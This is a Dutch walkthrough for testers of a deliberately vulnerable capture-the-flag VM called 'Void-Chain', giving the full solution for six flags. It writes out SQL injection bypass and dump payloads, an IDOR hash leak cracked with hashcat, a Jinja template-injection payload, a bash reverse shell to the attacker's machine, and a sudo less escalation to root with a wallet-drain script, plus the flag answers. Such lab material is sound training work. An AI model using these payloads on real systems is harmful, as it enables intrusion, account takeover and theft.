# Void-Chain — Walkthrough & test-gids

Voor de crew/testers. Hoe je de room speelt, welke tools je nodig hebt, en **waar je
alles vindt**. Zes vlaggen: 3 via de browser (web-pad) + 3 via de Linux-keten.

> Vervang `<TARGET>` door het IP van de Void-Chain-VM en `<KALI-IP>` door het IP van
> je Kali-machine (`ip a`).

---

## 0. Benodigde tools (Kali)

| Tool | Waarvoor | Install |
|------|----------|---------|
| Webbrowser + DevTools | registreren, reviews, "view source" (verborgen hints) | standaard |
| `curl` | API's/endpoints snel bevragen | standaard |
| `nmap` | poortscan / service-detectie | `sudo apt install nmap` |
| `gobuster` of `ffuf` | directory-/endpoint-enumeratie (verborgen login) | `sudo apt install gobuster ffuf` |
| `netcat` (`nc`) | reverse-shell listener | standaard |
| `hashcat` of `john` | MD5-hashes kraken | standaard op Kali |
| `rockyou.txt` | wordlist | `/usr/share/wordlists/rockyou.txt.gz` → `gunzip` |
| Burp Suite (optioneel) | requests onderscheppen/herhalen | standaard op Kali |
| `python3` | tty-upgrade van de reverse shell | standaard |

Wordlists voor gobuster: `/usr/share/wordlists/dirb/common.txt`.

---

## 1. Opstarten (op de VM, eenmalig)

```bash
cd /opt/voidchain            # of waar de repo staat
sudo ./vm/setup.sh           # bouwt de Linux-keten + start de portal op :80
sudo ./vm/verify.sh          # controleert of alles klopt
```

De portal is dan bereikbaar op `http://<TARGET>/`.

---

## 2. Recon

```bash
nmap -sV -p- <TARGET>                 # vindt poort 80 (Flask/Werkzeug)
curl -s http://<TARGET>/robots.txt    # wijst naar /admin-backup/  (let op: dwaalspoor!)
gobuster dir -u http://<TARGET>/ -w /usr/share/wordlists/dirb/common.txt
```

**Belangrijk:** de login-knop staat niet in het menu. Bekijk de **paginabron**
(Ctrl+U) van de homepage — onderaan staat een comment:

```html
<!-- legacy staff portal still live at /login — TODO: migrate to SSO -->
```

Dat is de verborgen **staff-login** (`/login`), die je voor vlag 2 nodig hebt.
Gobuster vindt `/login`, `/careers`, `/reviews`, `/account/login` ook.

---

## 3. Web-pad (vlaggen 4–6, alleen browser/curl)

### Vlag 4 — `VOID{admin_sqli_bypass}` (SQLi auth-bypass)
Ga naar **`/account/login`**. Vul als gebruikersnaam in:

```
' OR '1'='1' --
```
Wachtwoord: wat dan ook. Je logt in als **admin** en het dashboard toont de vlag in
de oranje banner bovenaan.

### Vlag 5 — `VOID{account_takeover}` (IDOR → hash kraken)
1. Open **`/reviews`** en de losse reviews → je ziet gebruikersnamen (bv. `l.carter`,
   `m.okafor`, `d.volkov`) en in het detail hun e-mail.
2. Vraag per gebruiker het profiel op (IDOR, geen login nodig):
   ```bash
   curl -s http://<TARGET>/api/profile/l.carter
   # {"username":"l.carter","email":"...","role":"trader","password_hash":"<md5>"}
   ```
3. Kraak de hash:
   ```bash
   echo "<md5>" > hash.txt
   hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt
   # l.carter -> sunshine   (m.okafor -> princess, d.volkov -> qwerty123)
   ```
4. Log in op **`/account/login`** met die gebruiker + gekraakt wachtwoord → het
   dashboard van het slachtoffer toont `VOID{account_takeover}`.

### Vlag 6 — `VOID{pii_disclosure}` (PII-disclosure)
De reviewlijst toont alleen korte tekst. Open de **detailpagina** van elke review
(`/reviews/<id>`) — die lekt de e-mail. In het detail van de **admin-review**
(`/reviews/4`) staat de vlag verstopt in de tekst.

---

## 4. Linux-pad (vlaggen 1–3)

### Vlag 1 — `VOID{recruit_breach}` (upload → SSTI → RCE)
Het careers-portaal haalt geüploade bestanden door de template-engine (SSTI).

```bash
# 1) listener op Kali
nc -lvnp 4444

# 2) maak cv.pdf.html met deze inhoud:
{{ cycler.__init__.__globals__.os.popen(request.args.get('c')).read() }}

# 3) upload via http://<TARGET>/careers  (knop "Submit application")

# 4) commando uitvoeren (output in de browser):
http://<TARGET>/careers/uploads/cv.pdf.html?c=id

# 5) reverse shell (URL-encode de spaties/tekens in de browser of met curl):
?c=bash -c 'bash -i >& /dev/tcp/<KALI-IP>/4444 0>&1'
```

In je listener krijg je een shell als `www-data`:
```bash
www-data$ cat flag1.txt          # in de portal-map
VOID{recruit_breach}
# upgrade je shell:
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

### Vlag 2 — `VOID{db_breach}` (SQLi + hash kraken)
De verborgen **staff-login** `/login` is kwetsbaar. Dump de `users`-tabel:

```
gebruikersnaam:  ' UNION SELECT user,pass_hash,3 FROM users-- -
wachtwoord:      x
```
Je ziet o.a. `dev : 21232f297a57a5a743894a0e4a801fc3`. Kraken en van user wisselen:

```bash
echo "21232f297a57a5a743894a0e4a801fc3" > dev.txt
hashcat -m 0 dev.txt /usr/share/wordlists/rockyou.txt   # -> admin
www-data$ su dev            # wachtwoord: admin
dev$ cat /home/dev/flag2.txt
VOID{db_breach}
```

### Vlag 3 — `VOID{hot_wallet_drained}` (sudo → root → drain)
```bash
dev$ sudo -l
    (root) NOPASSWD: /usr/bin/less
dev$ sudo less /etc/profile
    # typ in de pager:  !/bin/bash
root# cat /root/wallet/keystore.json
root# python3 /root/drain.py --key /root/wallet/keystore.json
    [+] Transfer OK. Hot wallet drained.
    VOID{hot_wallet_drained}
root# cat /root/flag3.txt        # staat er ook los
```

---

## 5. Dwaalsporen — hier verlies je tijd (geen vlag)

| Dwaalspoor | Waarom het doodloopt |
|-----------|----------------------|
| `.env` met `WALLET_PRIVATE_KEY` | testnet/lege wallet; `drain.py` weigert hem (saldo 0) |
| `/robots.txt` → `/admin-backup/` | alleen een plagende HTML-comment, geen echte vlag |
| `/backup/config.old` (`admin:Winter2024!`) | die credentials werken nergens |
| `/api/debug` (`root:toor`) | die gebruiker bestaat niet |

---

## 6. Waar vind je wat — overzicht

| Flag | Soort | Locatie / trigger |
|------|-------|-------------------|
| `VOID{recruit_breach}` | 1 | `flag1.txt` in de portal-map (na RCE als www-data) |
| `VOID{db_breach}` | 2 | `/home/dev/flag2.txt` (na `su dev`) |
| `VOID{hot_wallet_drained}` | 3 | `/root/flag3.txt` + `drain.py`-output (na root) |
| `VOID{admin_sqli_bypass}` | 4 | admin-dashboard na SQLi-bypass op `/account/login` |
| `VOID{account_takeover}` | 5 | slachtoffer-dashboard na IDOR-hash kraken |
| `VOID{pii_disclosure}` | 6 | detail van de admin-review (`/reviews/4`) |

**Belangrijke endpoints:** `/` · `/careers` · `/reviews` · `/reviews/<id>` ·
`/account/login` · `/register` · `/dashboard` · `/api/profile/<user>` · `/login` (verborgen).

---

## 7. Resetten tussen tests

De service reset bij elke herstart (verse DB + lege uploads):
```bash
sudo systemctl restart voidchain
```
Handmatig: `rm -f void.db; rm -rf uploads/*` in de portal-map (wordt opnieuw opgebouwd).
